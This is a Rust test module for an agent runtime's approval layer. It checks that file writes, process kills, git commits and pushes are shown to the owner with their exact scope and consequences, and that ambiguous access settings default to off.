    #[test]
    fn there_is_no_blind_overwrite() {
        let blank_anchor = machine_mutation_approval(
            ExecutorBackedTool::MachineWriteFile,
            &json!({
                "path": "/Users/connor/Developer/Eevee/src/lib.rs",
                "mode": "replace",
                "old_string": "",
                "new_string": "everything",
            }),
        );
        assert!(blank_anchor.is_err());

        let mixed = machine_mutation_approval(
            ExecutorBackedTool::MachineWriteFile,
            &json!({
                "path": "/Users/connor/Developer/Eevee/src/lib.rs",
                "mode": "create",
                "content": "hello",
                "old_string": "a",
            }),
        );
        assert!(mixed.is_err(), "a create must not smuggle in a replacement");

        let no_change = machine_mutation_approval(
            ExecutorBackedTool::MachineWriteFile,
            &json!({
                "path": "/Users/connor/Developer/Eevee/src/lib.rs",
                "mode": "replace",
                "old_string": "same",
                "new_string": "same",
            }),
        );
        assert!(no_change.is_err());
    }

    /// The 19.5 GB case, from the owner's side of the glass: he is asked about
    /// a named training run, not about the integer 2044723.
    #[test]
    fn a_kill_approval_names_the_process_not_just_the_pid() {
        let rendered = approval(
            ExecutorBackedTool::MachineTerminateProcess,
            json!({
                "pid": 2_044_723,
                "expected_command": "python3.11 train.py",
                "signal": "kill",
            }),
        );
        assert!(rendered.exact_scope.contains("python3.11 train.py"));
        assert!(rendered.exact_scope.contains("2044723"));
        assert!(rendered.proposed_action.contains("SIGKILL"));

        assert!(
            machine_mutation_approval(
                ExecutorBackedTool::MachineTerminateProcess,
                &json!({"pid": 2_044_723}),
            )
            .is_err(),
            "a bare pid is a number nobody can evaluate"
        );
    }

    /// Push is not commit with a flag. The two render different consequences
    /// because they are different decisions, and only one of them leaves the
    /// machine.
    #[test]
    fn commit_and_push_are_separate_decisions_with_separate_consequences() {
        let commit = approval(
            ExecutorBackedTool::MachineGitCommit,
            json!({
                "repository": "/Users/connor/Developer/Eevee",
                "message": "Add the gated mutation tier",
                "paths": ["crates/eevee-runtime/src/machine_access.rs"],
            }),
        );
        assert!(commit.consequence.contains("Nothing leaves this Mac"));
        assert!(
            commit
                .detail
                .iter()
                .any(|section| section.body.contains("machine_access.rs")),
            "a commit approval lists the files it contains"
        );

        let push = approval(
            ExecutorBackedTool::MachineGitPush,
            json!({
                "repository": "/Users/connor/Developer/Eevee",
                "remote": "origin",
                "branch": "main",
            }),
        );
        assert!(push.consequence.contains("cannot undo"));
        assert_eq!(
            push.exact_scope,
            "origin/main from /Users/connor/Developer/Eevee"
        );
        assert_ne!(commit.consequence, push.consequence);
    }

    #[test]
    fn a_read_tool_has_no_mutation_approval_to_render() {
        assert!(
            machine_mutation_approval(
                ExecutorBackedTool::MachineReadFile,
                &json!({"path": "/tmp/a"})
            )
            .is_err()
        );
    }

    /// A patch long enough to scroll past is elided in the middle, so the tail —
    /// where the surprise usually is — survives.
    #[test]
    fn a_long_patch_keeps_its_head_and_its_tail() {
        let new = (0..500)
            .map(|index| format!("line {index}"))
            .collect::<Vec<_>>()
            .join("\n");
        let patch = rendered_patch("", &new);
        assert!(patch.contains("+line 0"));
        assert!(patch.contains("+line 499"));
        assert!(patch.contains("more line(s)"));
        assert!(patch.lines().count() <= MACHINE_PATCH_PREVIEW_LINES + 1);
    }

    #[test]
    fn an_ambiguous_switch_is_read_as_off_and_says_why() {
        let malformed = resolve_machine_access(None, Some(Ok("{not json")));
        assert!(!malformed.enabled);
        assert!(malformed.reason.contains("malformed"));

        let unreadable = resolve_machine_access(None, Some(Err("permission denied".into())));
        assert!(!unreadable.enabled);
        assert!(unreadable.reason.contains("permission denied"));

        let nonsense = resolve_machine_access(Some("maybe"), None);
        assert!(!nonsense.enabled);
        assert!(nonsense.reason.contains("not on or off"));
    }
}
